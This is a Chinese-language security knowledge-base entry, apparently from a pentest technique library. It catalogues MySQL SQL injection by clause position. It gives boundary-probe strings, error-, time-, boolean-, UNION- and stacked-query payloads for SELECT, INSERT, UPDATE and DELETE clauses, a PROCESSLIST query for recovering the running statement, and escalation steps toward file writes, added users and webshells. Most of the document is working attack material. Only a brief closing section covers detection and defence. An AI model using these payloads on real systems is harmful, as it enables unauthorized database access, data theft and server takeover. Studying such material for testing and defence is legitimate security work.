---
id: web-generic-sqli-mysql-clause-position-injection-matrix
title: MySQL 注入点按语句子句定位矩阵：SELECT/INSERT/UPDATE/DELETE 各 clause 的边界探测与 error/time/bool/UNION/堆叠 PoC，PROCESSLIST 还原当前语句
type: scenario
domain: web
path: web/generic/sqli
technique: mysql-clause-position-injection-matrix
aliases:
- MySQL 注入点定位
- 子句注入矩阵
- ORDER BY 位置注入
- LIMIT 位置注入
- HAVING 位置注入
- FROM 子句注入
- VALUES 子句注入
- PROCESSLIST 还原 SQL
tags:
- sqli
- mysql
- injection-position
- clause
- order-by
- limit
- having
- union
- stacked-query
- error-based
- time-based
- processlist
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-14'
updated: '2026-11-14'
verification:
  verified_by: verifier-V737
  verified_at: '2026-11-14T06:45:13+08:00'
  notes: 已对照原文（MySQL 注入备忘录，无图）核对：clause 边界探测串、SELECT/INSERT/UPDATE/DELETE 各子句 error/time/bool/union/stack PoC、PROCESSLIST 还原语句与原文一致；修正 PROCESS 权限描述与 PROCEDURE ANALYSE 弃用时间表述；dedup 候选均为 related（limit-procedure-analyse/stacked-query/union-seven-step），非同链。未执行 PoC。
---

## 一句话结论

拿到一个疑似注入参数时，先判断它落在哪种语句的哪个子句——SELECT 的 SELECT/FROM/WHERE/GROUP BY/HAVING/ORDER BY/LIMIT、INSERT 的 VALUES、UPDATE 的 SET/WHERE/ORDER/LIMIT、DELETE 的 WHERE/ORDER——每种位置的合法语法不同，边界探测串与 error/time/bool/UNION/堆叠 PoC 也要随之切换；盲测不知道原语句时，可给请求埋唯一标记串再从 `INFORMATION_SCHEMA.PROCESSLIST` 读回完整 SQL，按真实语句构造利用。

## 原理

- **子句决定可用的注入形态**：字符串值位置可直接用引号|管道闭合（`'|payload|'`）；数字/表达式位置直接拼 payload 或 `If(0,1,payload)`；ORDER BY/GROUP BY/HAVING 位置必须保持子句语法合法，通常用逗号追加一个新表达式（`order by 1 asc, <expr>`）；LIMIT 位置在旧版本可借 `PROCEDURE ANALYSE(<expr>,...)` 求值，或在支持多语句时堆叠。
- **UNION 的约束**：UNION 要求前后列数与类型兼容，且原作者查询若以 ORDER BY/LIMIT 结尾，需要把原 ORDER BY/LIMIT 纳入派生表或调整位置；UNION 分支自身不能带 ORDER BY（除非包在子查询里）。
- **堆叠注入的约束**：依赖数据库访问层允许多语句（如 PDO MySQL 的 `query()` 直执行、部分驱动/中间件），语句间用 `;` 分隔，常配合 `select!sleep(5)#` 等注释截断。
- **PROCESSLIST 还原语句**：`INFORMATION_SCHEMA.PROCESSLIST.INFO` 保存当前正在执行的 SQL 文本；请求里埋唯一串（如 `673245283`）后查询 `WHERE INFO LIKE '%673245283%'` 即可定位当前语句，再用 `SUBSTRING_INDEX` 截取标记串前后片段。无 `PROCESS` 权限时只能看到当前连接自己的线程（注入语句自身可见），查看其他会话才需要该权限。
- **报错/时间/布尔是可替换的“求值通道”**：同一子句位置只要能放表达式，就能把 `extractvalue(...)`（报错）、`if(0,1,sleep(5))`（时间）、`if(0,1,2)`（布尔）塞进去；选择哪种取决于回显与过滤条件。

## 触发条件

- 用户输入被拼进上述任一语句子句，且未参数化。
- 目标是 MySQL（`PROCEDURE ANALYSE` 自 5.7.18 起弃用、8.0 中移除；堆叠需访问层支持多语句）。
- PROCESSLIST 查看其他会话需要 `PROCESS` 权限；无该权限时仅能看到当前连接自己的语句，通常已足够还原当前 SQL。

## 利用步骤

1. **定位子句边界**：按参数形态套用探测串——`'|{poc}|'`、`"||{poc}||"`、`{poc}`、`If(0,1,{poc})`、`asc,{poc}`、`all {poc},`、`(SeLEcT!{poc})`、`{raw_string}|{poc}`、`` {raw_string}`|{poc}|`{raw_string} ``、`{raw_string},(SeLEcT!{poc}){random_string}`、`{raw_string}`,(SeLEcT!{poc})`{random_string}` 等；宽字节环境加 `\x81'|{poc}#`。
2. **还原真实语句（可选）**：在参数中埋唯一串，执行 `SELECT INFO FROM INFORMATION_SCHEMA.PROCESSLIST WHERE INFO LIKE '%673245283%' LIMIT 1`；用 `SUBSTRING_INDEX(INFO,{prefix},1)` / `SUBSTRING_INDEX(INFO,{suffix},-1)` 取标记前后片段，拼出完整原语句。
3. **按子句选 PoC**（见 PoC 节）：ORDER/GROUP/HAVING 用逗号追加表达式；LIMIT 用 PROCEDURE ANALYSE 或堆叠；VALUES/SET 用字符串闭合追加表达式。
4. **升级利用**：有回显且列数可对齐时走 UNION 直接取数；无回显时用报错函数或 `if(...,sleep(N))`；访问层支持多语句时用堆叠执行任意 SQL（含写文件/加用户）。

## PoC

各子句最小示例（`{payload}` 替换为 `database()`、`extractvalue(1,concat(0x2a,pi()))` 或 `sleep(5)` 等）：

```sql
-- SELECT 语句
select table_name FROM information_schema.tables limit 0,1 procedure analyse(100, extractvalue(1,concat(0x2a,pi())))
select table_name FROM information_schema.tables order by 1 asc, extractvalue(1,concat(0x2a,pi()))
select CREATE_TIME,count(*) FROM information_schema.tables group by CREATE_TIME asc, extractvalue(1,concat(0x2a,pi()))
select CREATE_TIME,count(*) FROM information_schema.tables group by CREATE_TIME asc having CREATE_TIME > '2020-02-03'|sleep(5)|''
select * FROM information_schema.tables where table_name='columns'|extractvalue(1,concat(0x2a,pi()))|''
select TABLE_NAME FROM (select!sleep(5))t
select ALL extractvalue(1,concat(0x2a,pi())), TABLE_NAME, TABLE_TYPE FROM information_schema.tables

-- INSERT ... VALUES
INSERT INTO user (name,password) VALUES('admin'|sleep(5)|'','123456')

-- UPDATE
UPDATE user SET name='admin'|extractvalue(1,concat(0x2a,pi()))|'',password='123456' WHERE id=1
UPDATE user SET name='admin123',password='123456' limit 0;select!sleep(5)

-- DELETE
delete from user where id=1&&extractvalue(1,concat(0x2a,pi()))
```

PROCESSLIST 还原当前语句：

```sql
SELECT INFO FROM INFORMATION_SCHEMA.PROCESSLIST WHERE INFO LIKE '%673245283%' LIMIT 1;
SELECT SUBSTRING_INDEX(INFO,{prefix},1) FROM INFORMATION_SCHEMA.PROCESSLIST WHERE INFO LIKE '%673245283%' LIMIT 1;
SELECT SUBSTRING_INDEX(INFO,{suffix},-1) FROM INFORMATION_SCHEMA.PROCESSLIST WHERE INFO LIKE '%673245283%' LIMIT 1;
```

## 变体与关联

- LIMIT 位置的专门展开见 [[web-generic-sqli-mysql-limit-procedure-analyse]]（PROCEDURE ANALYSE 版本边界与报错/延时 PoC）。
- ORDER BY 位置的其他真实案例：[[web-generic-sqli-craft-commerce-sort-orderby-time-blind]]、[[web-generic-sqli-filepress-order-orderby-time-blind]]。
- UNION 取数与文件读取见 [[web-generic-sqli-mysql-union-load-file-read]]；报错函数细节见 [[web-generic-sqli-error-based-extraction]] 与 [[web-generic-sqli-mysql-alternative-error-functions-version-matrix]]。
- 堆叠写文件在访问层支持多语句时可直接接 `INTO OUTFILE`/日志写马，见 [[web-generic-sqli-360webscan-stacked-outfile-webshell]]。

## 检测与防御

- 全量参数化查询（预编译绑定），禁止拼接；ORDER BY/GROUP BY/LIMIT 等结构位置用白名单映射，不接受原始表达式。
- 数据库账号最小权限：撤销 FILE、PROCESS、SUPER 等；业务查询与结构参数分离。
- WAF/审计覆盖子句位置的探测特征（`procedure analyse`、`order by ... if(`、`having ... |sleep`、`;select`）与 PROCESSLIST 访问。
- 生产关闭详细数据库报错，统一错误页；监控同一参数高频语法错误与异常 PROCESSLIST 查询。
